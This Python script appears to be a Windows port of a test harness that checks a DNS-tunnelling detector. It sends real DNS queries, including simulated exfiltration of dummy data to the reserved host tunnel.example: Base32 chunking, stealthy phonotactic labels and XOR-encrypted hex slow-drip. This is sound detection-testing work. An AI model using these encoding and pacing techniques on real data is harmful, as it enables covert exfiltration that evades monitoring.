#!/usr/bin/env python3
"""Windows port of tools/live_adversarial_test.py.

Differences from the original (kept in lockstep otherwise):
  * upstream resolver discovered via Get-DnsClientServerAddress (the
    original parses `resolvectl dns`, Linux-only)
  * there is no systemd-resolved stub on Windows: ALL phases are sent to
    the real LAN resolver, so every phase crosses the physical adapter the
    service captures on.
Phases and expectations are unchanged. All names use the IETF-reserved
tunnel.example for tunnel payloads; benign phases are ordinary lookups.
"""

from __future__ import annotations

import base64
import json
import random
import socket
import struct
import subprocess
import time
import urllib.request

API = "http://127.0.0.1:5050"
TUNNEL = "tunnel.example"

EVERYDAY = ["google.com", "youtube.com", "wikipedia.org", "github.com",
            "cloudflare.com", "netflix.com", "openai.com", "mint.org"]
SCARY = ["ransomware.com", "c2server.com", "botnet-zombie.io",
         "malware-download.net", "darkweb-c2.ru", "keylogger-shop.com"]
PHONETIC = ["bavoke", "taminor", "kelupa", "soravi", "mudane", "revaso",
            "pilo-k", "nuveda", "latomi", "gesura", "vokemi", "dapula"]


def upstream_resolver() -> str:
    """The real LAN/upstream resolver (Windows)."""
    try:
        out = subprocess.run(
            ["powershell", "-NoProfile", "-Command",
             "(Get-DnsClientServerAddress -AddressFamily IPv4 | "
             "Where-Object {$_.ServerAddresses} | "
             "Select-Object -First 1).ServerAddresses[0]"],
            capture_output=True, text=True, timeout=10)
        cand = out.stdout.strip()
        if cand.count(".") == 3 and not cand.startswith("127."):
            return cand
    except Exception:
        pass
    return "1.1.1.1"


def api(path: str):
    with urllib.request.urlopen(API + path, timeout=5) as r:
        return json.load(r)


def snap():
    t = api("/api/stats")["totals"]
    return t["queries"], t["flagged"], t["confirmed"], t["blocked"]


def dns_name_query(sock: socket.socket, server: str, name: str, txid: int):
    qname = b"".join(bytes([len(p)]) + p.encode()
                     for p in name.split(".")) + b"\x00"
    msg = struct.pack(">HHHHHH", txid & 0xFFFF, 0x0100, 1, 0, 0, 0) + qname \
        + b"\x00\x01\x00\x01"
    sock.sendto(msg, (server, 53))


def send_phase(sock, server, names, qps, jitter, rng):
    interval = 1.0 / qps
    for i, name in enumerate(names):
        target_t = time.time() + interval * (1 + rng.uniform(-0.2, 0.2))
        delay = target_t - time.time()
        if delay > 0:
            time.sleep(delay)
        dns_name_query(sock, server, name, i + 1)


def b32_tunnel_qname(payload: bytes) -> str:
    enc = base64.b32encode(payload).decode().rstrip("=")
    chunks = [enc[i:i + 50] for i in range(0, len(enc), 50)]
    return ".".join(chunks) + "." + TUNNEL


def hex_drip_qname(rng, plain: bytes) -> str:
    return plain.hex() + "." + TUNNEL


def main() -> int:
    rng = random.Random(20260906)
    upstream = upstream_resolver()
    stub = upstream                      # no 127.0.0.53 on Windows
    print(f"engine API: {API}   upstream resolver: {upstream}   "
          f"stub: {stub} (redirected to uplink)")

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    results: list[dict] = []

    def phase(name, expect, fn):
        nonlocal results
        before = snap()
        t0 = time.time()
        fn()
        time.sleep(4)  # let the engine flush + decide
        after = snap()
        d = {
            "phase": name, "expect": expect,
            "new_queries": after[0] - before[0],
            "new_flagged": after[1] - before[1],
            "new_confirmed": after[2] - before[2],
            "seconds": round(time.time() - t0, 1),
        }
        results.append(d)
        print(f"  -> {d}")

    print("[P1] benign everyday + scary names (false-positive trap)")
    def p1():
        names = [rng.choice(EVERYDAY) for _ in range(30)]
        names += [rng.choice(SCARY) for _ in range(12)]
        rng.shuffle(names)
        send_phase(sock, stub, names, 2.0, 0.2, rng)
    phase("P1 benign + scary names (uplink)", "0 new flagged", p1)

    print("[P2] loud Base32 tunnel — plaintext exfil (base-paper regime)")
    def p2():
        names = [b32_tunnel_qname(b"QUARTERLY-RESULTS-XLSX " + bytes([i]) * 2)
                 for i in range(30)]
        send_phase(sock, upstream, names, 6.0, 0.15, rng)
    phase("P2 loud base32 tunnel (uplink)", "flagged + confirmed decodes", p2)

    print("[P3] phonotactic stealth (Al Musa '25), ~7s pacing")
    def p3():
        names = []
        for i in range(20):
            label = "-".join(rng.choice(PHONETIC) for _ in range(2))
            names.append(f"{label}.sync.{rng.choice(EVERYDAY)}")
        send_phase(sock, upstream, names, 0.14, 0.0, rng)
    phase("P3 phonotactic stealth (uplink)", "stateful HIGH (mass/beacon)", p3)

    print("[P4] encrypted hex slow-drip: keystream XOR, 4-10B chunks, ~7s")
    def p4():
        names = []
        key = rng.randbytes(16)
        for i in range(20):
            plain = f"chunk-{i}-of-secret-document".encode()
            enc = bytes(b ^ key[i % len(key)] for b in plain)[: rng.randint(4, 10)]
            names.append(hex_drip_qname(rng, enc))
        send_phase(sock, upstream, names, 0.14, 0.0, rng)
    phase("P4 encrypted hex slow-drip (uplink)", "stateful HIGH (mass)", p4)

    print("[P5] fast periodic keepalive poller (beacon-guard negative control)")
    def p5():
        names = [f"keepalive-{i}.telemetry.internal" for i in range(15)]
        send_phase(sock, stub, names, 3.0, 0.0, rng)
    phase("P5 fast keepalive poller (uplink)", "0 new flagged (interval < 5s guard)", p5)

    sock.close()

    print("\n=== per-phase verdicts ===")
    for d in results:
        print(f"{d['phase']:44s} +{d['new_queries']:4d} q   "
              f"flagged +{d['new_flagged']:3d}   confirmed +{d['new_confirmed']:3d}   "
              f"({d['seconds']}s)   expect: {d['expect']}")

    total_flagged = sum(d["new_flagged"] for d in results)
    print(f"\nTOTAL flagged this gauntlet: {total_flagged}")

    try:
        ev = api("/api/events?limit=6")["events"]
        print("\nlatest risk events:")
        for e in ev:
            print(f"  {e['risk_level']:9s} {e['src_ip']:15s} "
                  f"{e['qname'][:48]:48s} {e['reasons'][:60]}")
        ss = api("/api/sessions").get("sessions", [])
        if ss:
            print("\nlive sessions:")
            for s in ss[:6]:
                print(f"  {s['src_ip']:15s} q={s['query_count']:4d} "
                      f"mean_mass={s['mean_mass']:6.2f} cv={s['interval_cv']} "
                      f"drip={s['slow_drip']} beacon={s['beacon']}")
    except Exception as exc:
        print("(api evidence unavailable:", exc, ")")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
